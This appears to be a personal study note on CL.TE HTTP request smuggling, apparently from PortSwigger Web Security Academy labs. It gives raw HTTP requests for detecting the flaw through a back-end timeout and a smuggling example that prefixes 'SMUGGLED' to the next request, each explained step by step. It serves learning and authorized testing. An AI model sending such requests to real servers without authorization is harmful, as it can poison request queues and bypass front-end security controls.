# CL.TE
- Front-end server uses the `Content-Length` header
- Back-end  server uses the `Transfer-Encoding` header
### Methodology
![alt text](image-4.png)

## Sanity Check 
```
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 0
\r\n
```
It should return `200`

## Detect CL.TE
![alt text](image.png)
In order to detect CL.TE, use the following content:
```
POST / HTTP/1.1
Host: 0acc006903e109a782fe7fc8005a00cd.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked
\r\n
3\r\n
abc\r\n
X\r\n
```
Front-end:
- Reads `Content-Length: 6` for content:
```
3\r\n
abc
```
Back-end:
- Reads `Transfer-Encoding: chunked`
- Then interprets the first chunk size as `3` with content `abc`
- A also expects that after `abc\r\n` there will be a new chunk size. But it doesn't come
![alt text](image-5.png)
> [!WARNING] As a result the Back-end times out

## Confirm
![alt text](image-6.png)

## Attack Example
```
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 13
Transfer-Encoding: chunked

0\r\n
\r\n
SMUGGLED
```

1. Front-end server processes `Content-Length: 13` and determines that the request body is `13` bytes long, up to the end of `SMUGGLED`. 
2. Back-end server processes `Transfer-Encoding: chunked` and so treats the message body as using chunked encoding. 
   - It processes the first chunk, which is stated to be zero length, and so is treated as terminating the request. 
   - The following bytes, `SMUGGLED`, are left unprocessed, and the back-end server will treat these as being the start of the next request in the sequence
